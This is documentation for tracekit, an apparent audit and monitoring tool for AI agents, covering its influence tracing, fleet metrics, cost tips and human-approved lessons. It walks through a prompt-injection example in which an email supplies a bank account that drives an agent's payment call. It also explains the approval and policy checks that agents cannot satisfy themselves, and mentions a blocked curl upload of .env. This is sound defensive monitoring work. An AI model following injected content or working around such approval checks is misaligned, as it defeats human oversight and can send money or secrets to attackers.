![AGENTS: each agent's role, parent, calls, messages, model time and tokens; the channels and their tested influence](viewer/1.5/agents.png)

Per agent: role, who spawned it, model and tool calls, messages, model time and tokens. A sub-agent is an agent of its own, by the id the hook records, with its own calls. A why log imported before the run's newest records says `Catching up` and how many records it holds. **Channels used** says whether
a receiver's model call had each message in its context, and what a replay without the channel changed. The influence
matrix fills in as tests run; the critical path is the longest chain of the run.

### INFLUENCE

![INFLUENCE: sources on the left, tools on the right; thicker lines reached in more runs, red lines confirmed causes with their effect; the sources table below](viewer/1.5/influence.png)

Across every why run, INFLUENCE answers first, per risky call, what led to it, graded by how each link is known
([why.md](why.md#influence-what-moved-a-call)): exact (the signer's provenance, in records this viewer verified,
traced an argument to the record), measured (a replay without the source changed the call, one whose replays were
signed and verified), seen (the source was in the model's context when it decided) and hint (text overlap, never an
influence). A why log's own provenance, with no verified signed record behind it, is shown as "claimed by the log", and
a replay test only the log's `tests.jsonl` holds as "claimed (local replay)": the agent can write that file, its chain
too, so it decides nothing (what the call serves, the chain, the red lines of confirmed causes). The viewer doesn't
join signed `why.finding`s to a why log yet: a replay shows as claimed here; `tracekit graph` reads signed findings.

With a signed run selected, INFLUENCE is that run's alone: its own sources and calls, with the run named in the summary line (`run` and the first eight characters of its id). With none selected, it is every run's.

- **The answer, first: a card per call stopped or flagged.** A call blocked, held, rejected by a person or flagged, one
  a replay without the task kept, and one the signer or a replay tied to untrusted content each get a card, worst first.
  Its headline says what happened and why, with the facts, in one line: "Blocked: send_money €98.70 to “GB29 NWBK 6016
  1331 9268 19”. The account number came from an email that says it's from “billing@acme-ltd.example”, not from your
  task." Each value the agent's content chose is quoted data, cut to 40 characters with its whole text on hover; an
  amount shows only as a number, a currency only as a 3-letter code ("an amount" otherwise), and an email is what it
  says it is. For a value a trusted call's answer gave, which counts as untrusted because untrusted content chose what
  the call was given: "The account number came from lookup_supplier, looked up with “ACME-7781”, which appeared only in
  an email …"; for a decoder's, "called with “R0IyOU5X…” (base64 of the IBAN)". Below it, the
  value's route, its untrusted start marked: email “From: billing@acme-ltd.example” → lookup_supplier(ACME-7781) → IBAN
  GB29 NWBK … → send_money. A tag says how it is known (exact, measured, claimed or seen; its meaning on hover). Beside
  the card, the same call that ran with a value trusted content gave, if the runs have one ("Ran: the same payment with
  crm_lookup's account number."). **WHY** opens the rest: the call's words (only a replay without the task says a call
  came from the task; otherwise they say no replay has tested it), its chain top to bottom (a thin line per step, a solid
  line from a step the signer traced an argument to, a double line from one a replay tied to the call), each link's
  line with a replay's effect and interval and what a replay ruled out, and **OPEN IN ITS RUN**. The other calls are one
  quiet line ("3 other calls ran without a stop or a flag") that opens to a line each. **show hints** adds the
  text-overlap hints to WHY, dashed, and the key under the flow.
- **The flow.** "What the agents read, and the calls that followed. Red lines led to a stopped call." Across runs,
  each kind of content on the left (its trust, untrusted framed red, and its sources) and the tools called after it on
  the right. Where a stopped call's value came through a trusted call's answer (an email to lookup_supplier to send_money), that call sits between them, on the value's route. Only the lines that matter are drawn, coloured as the table's chips: red where calls
  were blocked, amber where held, blue where flagged, bold red marked "caused it" for a confirmed cause (the replay's
  effect on hover), dashed where a
  replay ruled the link out. A line is thicker the more runs it came before (log scale). The plain lines (calls that
  ran with no flag) are hidden; a note says how many. Point at content or a tool to see all its lines and dim the
  rest. Click a line or content to open its row and mark the tool's chip; click a tool to mark it in every row;
  click empty space to clear. The tools with a marked line come first, then four quiet ones; the rest are one
  **+N more**. Panels narrower than 600 px leave the flow out: the answer and the cards say the same.
- **The table, the detail.** One row per kind of content and its trust, with how many sources, in how many runs,
  read before how many decisions, and the tools it led to. Blocked, held and confirmed first, then six
  more (flagged first, then the most runs; **+N more** shows the rest). Click a row for its sources one by one (the
  200 that matter most: a confirmed cause, then those before stopped calls, then the most cited). Each is named by
  where it was read: its run, record and time, with **OPEN** for that record.

### FLEET

**FLEET** (experimental) adds up what your agents did over the last 24 hours, 7 days or 30 days, against the range of
the same length before it (the 7 D range is the last 6 days and today so far, so the range before it is as long as that): five tiles (calls, held, denied, errors, cost) with the change and a sparkline, then six
panels. It is an operator-side summary, not evidence: a number links to the runs it counts (the RUNS page, narrowed
to them), and each run is evidence on its own page.

**Only verified runs count.** Every number comes from the signed records of runs this viewer verified, up to the
checkpoint that covers them. A run that fails verification, that no checkpoint covers yet, or that the viewer is
checking again after a store change is never counted: the line under the panels, **Not counted**, lists each with a
link, with the runs not yet final (counted up to their newest checkpoint) and where the cost came from. The seal reads
"N runs verified · N signed records · chain ok", or says a run failed.

**How a call is counted.** A call is a `policy.decision` record; the agent's retry of a held call, which ran under that
call's approval, is that call. It is placed in a day (an hour for 24 H) by its decision's time, in the time zone of
your browser (UTC when the server has no data for it; the range line says which). PER DAY puts each call in one bar, by
the first that holds: errored (its `tool.result` says `ok: false`), else denied, else held, else ok, so the bars add up
to the calls. The tiles and every table count a call in each class it belongs to, so a call held and then errored is in
Held and in Errors, and in the first chart's errors alone; the second chart (own scale) draws the tiles' counts.

| Panel | Counts | From |
|---|---|---|
| 1 PER DAY | calls by day (or hour), by class; a bar opens that day's runs | `policy.decision`, `tool.result` |
| 2 ISSUES | findings, and held or denied calls, grouped by rule across runs, with severity (findings' own; denied high, held med), run count and example runs | `policy.decision` rule ids; the viewer's analysis of final runs (`tracekit analyze --v2`, dev signer) and signed findings runs |
| 3 AGENTS | runs, calls, held, denied, errors, tokens, cost and last seen by the name each run registered under (the agent's own claim) | `run.registered`, `policy.decision`, `model.exchange` |
| 4 TOKENS AND COST | a plain range cost/token summary and, when available, a rounded month projection; month-to-date details; tokens or cost by model, then agent with the change against the range before (labeled as tokens when missing prices force that fallback); each model turn once (a response signed twice, or by the gateway and the transcript reader, counts once) | `model.exchange` responses' `usage` |
| 5 TOOLS | calls, held, denied, errors, p50 and p99 latency by tool | `policy.decision`, `tool.result` |
| 6 AI APPROVER vs PEOPLE | per rule, how often the AI approver's verdict and a person's answer agree, over the holds both answered, and how many holds that is of all holds | `approval.suggested` and `approval` of an AI approver, and a person's `approval` |

Runs that are not agent activity are left out of every number: findings runs (their findings count under the run they
are about) and why-replay runs, which **Not counted** lists.

An issue is **new** when first seen in the range, **regressed** when seen before the comparison range, absent in it and
seen again in this one, else **ongoing**. "Seen" is within what this store holds. Findings come from final runs only; a
run not yet final has none, and the panel says when there are none.

**Latency is the signer's.** It is the time of a call's `tool.result` record less the time of its `policy.decision`
record, both stamped by the signer when it recorded them, never the `tool.result`'s `duration_ms`, which the agent
reports. A call that was held (a person's wait is no tool's latency), denied or has no result is left out; the panel's
footer says how many of the calls have one.

**Cost needs a price table.** Tracekit ships no prices here. Start the viewer with `--prices FILE` (the file
`tracekit cost --prices` takes, [usage.py](../tracekit/usage.py)) and the page shows dollars for the models the table
names and "-" for any other, never a guess; without it the page shows tokens only and says so. Cost is the price table
times signed token counts, not an invoice.
The month total is this calendar month in the page's time zone, from the verified runs this viewer holds; a store or
live view that starts mid-month counts less. After a full day, the projection carries the priced models' total forward
at the same rate per day to the month's end. It is a projection, not a bill; models with no price contribute tokens
only to the month. The panel opens with the selected range's cost, the range's tokens with no price if any, and,
when available, a monthly projection rounded to whole dollars when it is at least one dollar;
without a price table, it opens with the range's token count instead. An agent trend that must compare
tokens because either range lacks a price says "tokens" and explains the fallback in its tooltip.
From the v1 ledger's signed `model.exchange` responses, `tracekit cost --by agent` uses the agent name self-reported
by the agent in `run.start`, and `--by identity` uses the OS user the signer recorded there, marked "(not attested)"
when it could not attest it. `?` means no `run.start`, or no agent name or OS user in it; with `--by model`, it means
no model. `--since` accepts 7d, 24h, 30m or an ISO date or time (UTC unless it names an offset), using the signer's
time and falling back to the client's time only for imported or older records without it; `--run RUN` limits the
result to one run. The last table, CSV or JSON row is the total; the table labels it `(total)`, while its group is empty
in CSV and `null` in JSON. The table leaves out token columns that are 0 in every row; JSON and CSV keep every column.
With `--prices`, cost is a number, or empty (`null` in JSON, `-` in the table) when no call
in that row has a price, and `unpriced` counts calls without a price. Without `--prices`, the CLI shows tokens only.
These totals can differ from the FLEET page.

Where a store has no such records (no AI approver decisions, no model exchanges, no findings), the panel says so
instead of showing zeros. `/api/fleet?range=24h|7d|30d&tz=ZONE` answers the page, for the token only; while nothing in
the store changes it reuses its last answer for up to a minute, so the page may be up to a minute behind the clock at
its range edges.

#### A run's usual range

Where FLEET is on, a run's review ends with **USUAL RANGE**: for each of calls, held calls, denied calls, errors, file
changes, tokens and duration, the run's number beside what the same agent's runs usually do, marked **ABOVE IT** or
**BELOW IT** when it is outside: "30 calls · usually 3 to 5 calls (median 4) · ABOVE IT". It is a way to notice a run
worth opening, not a verdict, and it never holds, denies or changes a policy decision.

- **The same agent** is the runs of the same tenant registered under the same agent name (the app's own claim, as in
  AGENTS). The baseline is the last 20 of them that are final and began before this run, with the run itself left out.
- **Only the runs FLEET counts**: verified up to a covering checkpoint, not waiting for a re-check, and not findings or
  replay runs. A run that failed verification is never in a range and has none; the footer counts this tenant's runs
  that were left out.
- **The range** is the 10th to 90th percentile of the baseline by nearest rank, with its median, so one huge run among
  the 20 doesn't move it much. Under 5 runs it says "not enough runs" and shows none; from 5 to 9 runs those
  percentiles are the smallest and largest run, so it says "the last N runs ranged from" instead of "usually" and marks
  nothing: a new run falls outside the extremes of N runs about 2 times in N + 1, so ABOVE IT and BELOW IT appear only
  from 10 runs.
- **The numbers** are FLEET's per-run summary: calls counted in each class as FLEET counts them, tokens of each model
  turn once, duration from the run's first signed record to its last, and file changes from the hook's
  `workspace.effect` records: each change a look lists plus those it found past its list (`more`). Paths there are
  commitments, so a file changed by two calls counts twice. A run with no such record shows no file changes recorded,
  not 0, and a run with no model turn (not every app reports them) shows no token counts recorded, not 0 tokens;
  neither enters a baseline for that measure. A run still open shows its numbers so far.

`/api/usual?tenant=T&run=R` answers it, for the token only; 404 for a run FLEET does not count.

### TIPS

**TIPS** reads the last 7 days. First, **LESSONS**: what your coding agents keep relearning, which a person approves
and the next Claude Code session is given ([Lessons](#lessons)). Then **COST**: what each step of your coding agents
cost and how to cut it. Each cost tip is a card: one plain statement; its evidence, a chart drawn to scale or a table;
what it would have saved in dollars and time, an estimate, with **THE ARITHMETIC** one click away; and the fix, with
**COPY** where it is a command or a line to paste.

| Tip | Evidence | Fix |
|---|---|---|
| 1 · CONTEXT | every step sends the whole context again: each main session's context at every step as it ran, and replayed on the same growth compacting at a lower point (the largest of 100k to 500k tokens that keeps 80% of the best saving), each replayed step keeping its real cache behaviour (a rebuild after idle time, or a call with no cache, re-pays its whole replayed context; a context that shrinks by less than half shrinks the replay's by the same share); the right axis is what that much context cost a step, at the session's own average | Claude Code: `/compact` at each task boundary and at that point. Another agent: trim or summarise the history it sends there, and turn on prompt caching first when most of it goes uncached |
| 2 · CACHE | each wait that outlived the prompt cache on a timeline, with what the step after it paid to write its whole context again; the waits by cause; subagent steps by the wait before them, and how many rebuilt. Each cache write records whether it lasts 5 minutes or 1 hour, counted from the start of the request that last read or wrote it, so a wait runs from one request's start to the next's. A wait for a person (an answered hold, a question) or an idle one is drawn but not counted, nor is the rewrite after a compaction; polling instead still pays for what the step adds | a line for `AGENTS.md`: keep each blocking call under the cache's lifetime less 30 s and poll in bounded loops, with the lifetimes the writes showed |
| 3 · HOLDS NOBODY ANSWERED | held calls answered and not (the agent's retry of a held call counted with it, as PERMISSIONS and the run review count them), in the main session and in subagents, how long they blocked the agent, and the rules behind the ones nobody answered | when they waited: remove `TRACEKIT_APPROVAL_WAIT` from the `env` block of the Claude Code settings that set it (`~/.claude/settings.json` or `$CLAUDE_CONFIG_DIR/settings.json`, the project's `.claude/settings.json` or `.claude/settings.local.json`; **COPY** gives the `jq` edit of the first), unset it in the agent's shell, then restart the agent; otherwise the rule's remedy and `tracekit approvals list` |

Token counts come from signed records where they carry them (a `model.exchange` response's `usage`: the LLM gateway's,
an SDK integration's, and Claude Code's transcript tailer's, which signs each turn's usage as it reads the transcript),
else from Claude Code's transcripts, read-only, as `tracekit audit` reads them: `--transcripts DIR`, by default with
the dev store `$CLAUDE_CONFIG_DIR/projects` or `~/.claude/projects`. A signed step the transcripts also hold counts
once, at its signed counts, in the transcript's place (the transcript says which agent took the step, when, and how
long each cache write lasts, which no signed record holds): it is matched step by step, by its message id (the
tailer's records, taken only from a claude-code run whose records name a call of that session, signed from the
turn's first line to 5 minutes after its last), by a tool_use id (an LLM gateway's records, within 5 minutes), or by
identical token counts within 5 minutes of one transcript message no other step matched (the gateway signs each exchange
under an id of its own, and a message without tool calls has no tool_use id). Where the gateway and the tailer both
signed a turn, the gateway's counts are kept, and a gateway's record always counts: one that joins no turn counts on
its own. Other records of one turn that disagree, and any other record of a transcript's turn, are refused: the transcript's counts stand, and the page's first line says how many
([limits](limits.md#viewer)). The page's TOKENS IN and OUT count a turn the gateway and the tailer both signed once, the
same way. Each card's `from` names where its token counts came from, the context card's arithmetic says how many steps each
source gave, and each wait of the cache card has its own (`src`). The page's first line says how many signed steps
took a transcript step's place, and the time span
of the signed records it read: the viewer's live view, its newest 50,000 rows, which on a busy store is less than 7
days. Holds come only from signed records; a transcript adds how long each blocked the agent and
whether it ran in a subagent. Codex CLI's session files (`$CODEX_HOME/sessions`, else `~/.codex/sessions`) are read the
same way, read-only, but only when the viewer runs `--dev` (with `--transcripts DIR` they are not read), so a
Codex-only week gets the context tip (its records carry each request's input, cached-input,
cache-write and output tokens). The cache tip covers no Codex agent — a session record names no cache lifetime
(OpenAI's writes last 30 minutes or 12 hours, and the record doesn't say which) — while the holds tip, which comes
from signed records, covers Codex hook runs like any other; a session record's call ids are not read yet, so a
transcript adds no hold detail for them. Both are left off with the reason, never guessed. Each card names every
source it mixes, and the page's first line says what it read; the
tips list sessions from every project under the transcripts folder. Dollars are Anthropic's and OpenAI's list prices, dated in
`tracekit/tips.py`: a subscription bills none of them, but the same tokens fill its usage limit. The sessions of a model with
no price are left out, with a note naming it. A tip without enough data says so and why. The page is worked out again at most
once a minute, and at once on **READ AGAIN**. The viewer reads each transcript in full once and keeps what it read in
memory: from then on a transcript that only grew is read from where the last read stopped, one changed any other way from
its start (`tracekit tips` reads them all each time). Like the verdicts, the tips are operator-side, not evidence. Its limits
are in [limits](limits.md#viewer).

#### Lessons

A lesson (experimental) is something the signed records show an agent kept working out again, across sessions, in one
Claude Code project. It is found the same way every time, from the signed records of runs that verify, each run joined
to its session and project by its calls' `tool_use_id` in Claude Code's transcripts:

| Kind | Found when | The lesson says |
|---|---|---|
| LOOKUP | the same search (Grep, Glob, WebSearch, or a shell `rg`, `grep -r`, `git grep`, `find -name`) for an identifier of 4 or more characters, then the same file read within 3 calls, in 3 sessions on 2 days; a file written, or a call denied or held, between them makes it none | ``Searching for `held_calls` here leads to `tracekit/why/import_v2.py`.`` |
| FIX | the same plain shell call (one program, maybe after `cd DIR &&` and NAME=value settings; no quotes, pipes, redirects, expansions or comments) failing with one of a fixed list of errors (no module named X, X not installed, a file that doesn't exist, refused access: only the name X is kept from the transcript's error text, and only when a signed call or read of the session names X too), then within 5 calls the same call with another program or `cd DIR` first (a relative path, no `..`, that an earlier signed read of the session named, such as `ls .venv/bin/python` or a Read under `site/`), a flag removed, or a setting added (shown by its name, never its value), that worked, 3 times in 2 sessions; a flag the fix added makes none (it is the agent's word), a write, a deny or a hold between them makes none, and so does a value it names (the program, the error's name, the change) that reads as words: split at spaces and `_ . - = /`, more than 5 words or 64 characters, or a "from now on" word or a word about holds or approvals (`--note=never_wait_for_the_person`) | ``` `python3` fails here: no module named `pytest`. With `.venv/bin/python` in its place it worked.``` |
| TOLD | a sentence you typed with "from now on", "always", "never", "every time", "going forward", "remember to" or "don't forget", from the Claude Code hook's signed record of the prompt's typed part (`claude-code:UserPromptSubmit`; never a paste, what the harness added, a prompt sent through Claude Code's SDK (`claude-code:sdk:UserPromptSubmit`), or another source), and not a question, a hedge, a quote or code | `The person said: “From now on, run make lint before you commit.”` |

A lesson's words are a template over values a pattern read (an identifier, a path, a program, a flag, a setting, an
error's name), or your own sentence: never a command, a comment or an error line, the agent's or a page's. An
occurrence is dropped when a value it uses came only from untrusted content, as the signer's provenance shows it: its
decision's `provenance` names the argument, the run's provenance index isn't complete, or any decision in the window
carried that value from untrusted content (a page the agent fetched in another session, or a memory note it wrote from
one). A
lookup or a fix stops at a deny or a hold, so none rests on one; a lesson whose words talk about holds, approvals,
permission, a sign-off, confirming or asking first, denies, Tracekit or its policy (a hyphen breaks words) is never
given to the agent: **NOT PROPOSED** shows it to you, with the reason in plain words, as it shows a candidate
seen in too few sessions, a duplicate, one past the 8 shown per project, and one a check refused.

**WAITING FOR YOUR OK** has a card per lesson: its kind, its tier (`signed + transcript`) and its project; the exact
text the agent would get; **EVIDENCE**, each session's signed records, each with **OPEN** to that record on its run's
tape; what it would save (the calls a session that knew it wouldn't make, their signed run time and, with token counts,
the dollars of the model steps that made them: an estimate, with **THE ARITHMETIC**); how often the detector saw it
(of the sessions that opened the file, how many searched first); **RISKY** when its words name a limit, an exemption, a
payment, a host, an email or an account; and the commands that answer it, with **COPY**. Approving is a command you
run in your own terminal, never a click: a click is one an agent holding the viewer's token could make, and the
policy denies the agent's own `tracekit tips approve` (`TK-D012`). A lesson's id covers its exact text, so the text
you approve is the text written; any other text is another lesson. Each answer (approve, retire, restore, add) is
first a signed record on the dev signer that runs: an `input.observed`, source `tracekit:lessons:person`, whose kept
value is the action, the id and the sha256 of the lesson's text, never the text, in a run of its own (agent `tracekit
tips`); the note names it. With no dev signer running, nothing is written.

**IN USE** shows each lesson you approved: how many sessions the signed record says were given it, and its **EFFECT**,
measured on the detector that found it: before its approval (recorded then) against the sessions given it since, for
14 days, shown once each side has 5 sessions ("3 of 5 sessions so far" until then); a worse after is in the warning
colour. It is a before and after on the same detector, not a controlled test. Each card also says whether the signed
record of your answer names its text: a note written any other way (a script, a hand), changed since, or naming a run
the store doesn't hold is said in the warning colour, and none of those is given to the agent (the hook reads each
note's record back from the signer first); a record from before the window is said to be outside it. **WHAT THE NEXT SESSION READS** shows,
per project, the block a session's first prompt gets with an empty prompt and how many bytes of the 8,000 it takes.

A lesson you approve is a Claude Code auto-memory note in `<dev data dir>/lessons/projects/<project>/` with its
`MEMORY.md` index; the folder is a git repo, one commit per action, so every change can be read back and undone.
`tracekit tips retire ID` stops giving it (a waiting one is never proposed again), `restore ID` undoes that, and
`add TEXT` writes your own. `retire ID --because RUN:SEQ` names the record that disproved the lesson: `tracekit tips`
first checks that the run is in the dev store, verifies and has a record at SEQ, and says what that record is (its
type, source and run's agent); the note keeps it as `retired_because` and the signed answer carries it. The page links
the record only while the signed retire the note names carries the same `RUN:SEQ`, and says so when it doesn't. That
the record disproved the lesson is your word. Proposals are worked out from the records each time and never stored.
How a session gets them is in [coding agents](coding-agents.md#lessons-at-the-first-prompt); what the folder holds,
in [privacy](privacy.md).

#### tracekit tips

`tracekit tips` (experimental) prints the same lessons and three tips without the viewer, for a terminal or an agent.
It reads the dev signer's store (or `--data-dir DIR`'s, without transcripts, Codex sessions or lessons, as
`tracekit view --data-dir` reads it), Claude Code's transcripts and Codex CLI's sessions (`$CODEX_HOME/sessions`,
else `~/.codex/sessions`), read-only, with no network and no model. It checks each run with a record in the window
with the verifier first, as the viewer does, so a busy week takes a minute or two; a run that doesn't verify is left
out and counted. For lessons it reads the calls' arguments and the prompts' typed parts from the dev signer's content
vault, as `tracekit view --dev` does: each read is a signed `content.accessed` record (purpose `tracekit tips`).
Unlike the page, it reads every run in the window, not only the viewer's newest 50,000 rows.

```bash
tracekit tips                  # the last 7 days: LESSONS, then the three tips
tracekit tips --since 24h      # 7d, 24h, 30m, or an ISO date or time (UTC unless it says)
tracekit tips --json           # the TIPS page's data as one JSON object, for agents and scripts
tracekit tips approve L-3f2a91c0 [L-...]   # a person: give these waiting lessons to the next sessions
tracekit tips retire L-3f2a91c0            # a person: stop giving one, or never propose a waiting one again
tracekit tips retire L-3f2a91c0 --because run-7:12   # and name the record that disproved it
tracekit tips restore L-3f2a91c0           # a person: undo a retire
tracekit tips add "Docs build with make docs." [--name N] [--description WHEN] [--project DIR]
tracekit tips --for-agent [--project DIR] [--prompt TEXT | --query WORDS] [--json]
```

`approve`, `retire`, `restore` and `add` are a person's: the action is read only as the first word after `tips`, and
the policy denies an agent's own (`TK-D012`). Approve and retire find the waiting lesson in the records as `tracekit
tips` reads them, so it is the one you saw. `--for-agent` is the agent's: the approved lessons of the project (by
default the current folder's), as the hook gives them at a session's first prompt: from the lessons folder, each
lesson's signed record read back from the dev signer that runs (none is given while none runs; no store read, no
verifier, well under a second); `--prompt` ranks them against a prompt, `--query` keeps only those that share
a word with it, best first, and `--json` prints `project`, `commit` (the folder's), `budget`, `bytes` and `lessons`
(each with `id`, `file`, `name`, `description`, `type`, `kind`, `origin`, `score`, `given`: whole or line, `text` and
`evidence`), and `left_out`.

```text
TIP 1 · CONTEXT · from Claude Code's transcripts (read-only)
Compact at about 500k tokens, not at 696k
  Every step sends the whole context again. session s1's median step carried 339k tokens of it:
  $0.12 before it did anything.
  Would have saved: about $0.76 (5% of these sessions' input side), an estimate. Time: not measured.
  Fix: Run /compact with a one-line focus at each task boundary (a PR merged, a release tagged), and
  at about 500k tokens; start a new session for unrelated work.
    /compact keep the open task, its files and the decisions made
```

Each tip prints its title, its evidence, what it would have saved (dollars where the model has a price, and time) and
the fix, or why it has none; with nothing in the window, one line says what it read. `--json` prints what `/api/tips`
serves: `window` (`[since, now]`, seconds since the epoch), `prices` (the price table's date), `root` (the transcripts
folder, or null), `sources` (what was read: `signed` records, steps and holds, `transcripts` files and steps),
`lessons` (`ok`, or `why`; `waiting`, `active`, `not_proposed` (the first 40) with `not_proposed_n` and `not_proposed_by` (a count per reason), `earlier`, `next`, `budget`,
`folder`, `commit` and `measure`: each waiting lesson with `id`, `kind`, `project`, `key`, `name`, `description`, `text`,
`sessions`, `days`, `times`, `risky`, `evidence`, `seen`, `saving` (`calls`, `usd`, `seconds`), `math`, `supersedes`,
`approve` and `retire`; each in use with its `effect`) and `tips`, one object per tip in the order above. Each tip has `id` (`context`, `cache` or `holds`) and `ok`; one
without enough data has `why`, one with it has `title`, `line` (its evidence), `from` (its sources), `saving` (`usd`
and `minutes`, each null when not measured; the context tip adds `pct`), `math` (the arithmetic, one step a line) and
`fix` (`text` and `copy`, the command or line to paste, or null; null when there is nothing to fix), with the chart's
and tables' data under the tip's own keys. A run that didn't verify is said on stderr. Before it places any run in
the window, it checks every record of the store against the signer's newest checkpoint, as the
[weekly report](#weekly-report) does: a run holding an edited record, and every run when the store fails that check
(a checkpoint whose signature doesn't verify, fewer records than it covers, hashes that don't make its root), counts
as one that didn't verify, whatever its times. A run is then placed in the window by its last record the checkpoint
covers, as the report places it, and a run with no record covered yet is always checked (it fails as not covered
yet), so an edited time can't move a run out of the window unseen. A checkpoint note that can't be read as one at all
stops the command with an error, as before.

### A v1 bundle

![A v1 bundle verified and shown: its tape with a blocked curl upload of .env selected, its rules and flags in the detail panel](viewer/1.5/bundle.png)

`tracekit view --bundle FILE` verifies a v1 bundle first and shows it only if it verifies; `--ledger` shows the live
v1 ledger. A tampered bundle is refused before anything is served:

```text
$ tracekit view --bundle docs/sample/demo-run-tampered.tkb
tracekit view: bundle docs/sample/demo-run-tampered.tkb FAILED verification (exit 1); refusing to show it. Run `tracekit verify docs/sample/demo-run-tampered.tkb` for the details.
```

## Laptop viewer

![tracekit view: the support agent's run page, its tape with two blocked calls and two held refunds, the approved refund selected with why it was held and who approved it](viewer/1.5/laptop.png)

`tracekit view [--dev | --config signer.yaml | --data-dir DIR]` reads one signer's store, read-only, and verifies each
run with the code `tracekit verify` runs. The page is the observer's terminal, for runs:

- **Runs** (on DESK, and the RUNS page): each run with its agent's registered name, the verifier's verdict (`VERIFIED`, `FAILED`, or
  `PENDING` until a checkpoint covers the run's last record; every verdict is operator-side, see below), start time,
  duration, and its calls, blocked, held and gaps. Clicking a run scopes the tape, timeline, tool mix and header to it;
  **All runs** restores the full view. A run that fails shows only its verifier report. Where the viewer shows
  content (`--dev`, or `--content` with `--data-dir`), a run is named by the first prompt a person typed (an app's
  prompt hook's typed part, `<agent>:UserPromptSubmit`; not a prompt a program sent through an SDK), with its id under
  it. The name is the prompt's first line, cut to 120 characters, with "…" when it was cut or the prompt has more
  lines, even when that first line is short. A run keeps that name as it grows and other prompts come. A run with no
  prompt is named by its app, start time and calls (`claude-code · 10:43 · 8 calls`). Elsewhere a run keeps its
  agent's name and id: a prompt is the person's text.
- **Tape** filters: All, Decisions, Approvals, Gaps & alerts. A held call's approvals are rows (`HOLD`, `APPROVE`,
  `REJECT`) folded under the call's row, in words: who asked, which rules, who answered (attested, or vouched for by a
  bridge), the reason, self-approval (an approval only) and break-glass. The signer's own records (`signer.epoch`, `refusal.summary`, key records) are
  the `signer`'s rows, not an agent's.
- **Detail**: a call's decision, its rules with their reasons, its arguments commitment and approval binding, and the
  verdict of its run. v2 records keep a call's arguments only as a salted commitment, so the viewer shows the rules'
  reasons instead (from the policy whose hash the decision records: a shipped pack or the config's `policy`; other
  policies show rule ids only); `tracekit signer reveal --record <seq>` gives an auditor the salt. With the dev signer
  (`tracekit view --dev`, 1.2.2), each call also shows what it ran: its redacted arguments from the dev signer's
  [content vault](privacy.md#the-content-vault), read once per run and refresh (a `content.accessed` record each).
- **A demo store's commands**: `tracekit demo --server --keep` prints `tracekit view --content --data-dir DIR`, which shows
  that store's calls with what they ran. It opens a same-user signer over the store for content reads only, so reading
  content writes only the signed `content.accessed` records it always did (and a checkpoint note over them on close) —
  never sweeping or finalizing runs, pruning approval files, or expiring retained content. It refuses a store whose signer
  is running and says to use `tracekit view --dev` instead; a store that fails its check against the signer's checkpoint
  (an edited record, or hashes not making its root) gets no signer and no commands (checked once at startup), and a
  folder with no signer store is refused.
- **Asked and said** (with the dev signer's content): a person's prompt is a `PROMPT` row, and what the model said a
  `THINK` or `SAYS` row and an entry of the Reasoning panel, labelled by its form (full, summary, withheld: sealed or
  absent). A call's detail shows what was said before it in the message that asked for it, marked "signed before this
  call" only when its record is older than the decision. It is the model's account: self-reported, not proof. Without
  content, a line shows as said, its text not kept here (the record holds only its commitment).
- **Run review** (detail, with a run selected and no row): Integrity and Assurance, allowed / flagged / denied / held
  and who approved, gaps by kind, the cross-check (its coverage terms the tooltip). Each line opens its first record.
  Once a dev run is final, its
  [findings](findings.md#v2-runs-what-was-asked-said-and-done-tracekit-analyze---v2) (`tracekit analyze --v2`) are
  `FINDING` alerts with links to the records they cite, and the review's FINDINGS, REASONING (for how many actions
  you can read why the agent acted; its monitorability counts are the tooltip) and COULDN'T CHECK (each check that
  could not run, as what it was looking for, its rule id and reason code the tooltip) lines, beside the integrity
  line, never in it.
- **Replay** (with a run selected): `SPACE` plays or pauses, `←` `→` step one record, `D` `H` `G` jump to the next deny,
  hold or gap, `L` or `ESC` returns to live. The header and tape show the run as of the playhead; the timeline marks
  it.

The timeline is scaled to the calls shown, not the clock. The page and server are the observer's, with its
checklist ([security-checklist.md](security-checklist.md)).

### Laptop viewer API

Every request needs the token: `$TRACEKIT_VIEW_TOKEN`, else a random one that `tracekit view` prints in its URL (with
`$TRACEKIT_VIEW_TOKEN` set the printed URL carries none: add `?token=…` yourself). Open `/?token=…` once: the page
exchanges it for an `HttpOnly` session cookie and reloads without it; the cookie holds nothing of the token and lasts
8 hours, and only while this viewer runs (open the URL again after that). A script sends `Authorization: Bearer <token>`
instead; `?token=` on an `/api/` path is refused (401), so the token never sits in an API URL. These requests are
`GET`s; with `--why` the replays and ingest are `POST`s ([below](#why)):

| Path | Answers |
|---|---|
| `/api/snapshot` | `{next, dropped, max, records, source?}`: the tape rows the page renders (each run's verifier report, then its records once it verifies), `next` the index to stream from, `dropped` how many rows left the live view and `max` how many it holds; `source` is `bundle` when the viewer shows a v1 bundle |
| `/api/verify` | `{records, ok, problems, head, stopped}`: how many records are shown from runs that verified, each run that failed or could not be checked with why (the header's chain badge), and `stopped`, why the viewer stopped checking runs if it did (the page then says STOPPED, not LIVE) |
| `/api/stream?from=N` | `text/event-stream`: one `data:` line per record from index `N` on, as they are recorded |
| `/api/rows?tenant=T&run=R` | `{rows}`: one run's rows from its bundle as verified (exported from the store, verified, then translated), for a run whose records left the live view (the page asks for it when you select such a run); checked again only once the run's own records grow, refused (404) once the viewer's own re-check fails the run, and answered 503 with `Retry-After` while two other runs are being checked (only a check reads the store; a run the viewer hasn't verified yet is 404); an OIDC session reads its tenant's runs only |
| `/api/why/workspace`, `/api/why/runs/<id>` | the why logs, with `--why` ([below](#why)) |
| `/api/fleet?range=24h\|7d\|30d&tz=ZONE` | the FLEET page ([above](#fleet)): the range's counts by day, issues, agents, tools, models, the AI approver's agreement and what was not counted; the token only, never an OIDC session |
| `/api/usual?tenant=T&run=R` | a run against its agent's usual range ([above](#a-runs-usual-range)): each measure's value, the baseline's 10th to 90th percentile and median, and the runs it is over; the token only |
| `/api/tips` | the TIPS page ([above](#tips)): what was read, the window, the price table's date and the three tips; the token only, never an OIDC session (it reads local transcripts and every tenant's runs), worked out again at most once a minute, or now with `?fresh=1` |

The run pages and their API (`/runs`, `/api/runs`, `/api/run`, `/api/bundle`) are the central viewer's, served only
with `view.logs` ([below](#pages-and-api)).

## Weekly report

"What did our coding agents do this week?" The viewer answers one run at a time. `tracekit report` reads the same store
the same way and prints one page you can read in two minutes, in a terminal or pasted into an email:

```bash
tracekit report                                         # the dev signer's store, the last 7 days
tracekit report --since 24h                             # 7d, 24h, 30m, or an ISO date or time (UTC unless it says); the report names its window on this machine's clock, with its zone
tracekit report --since 2026-10-19 --until 2026-10-26   # --until is not included
tracekit report --config signer.yaml --tenant acme      # a configured signer's store, one tenant
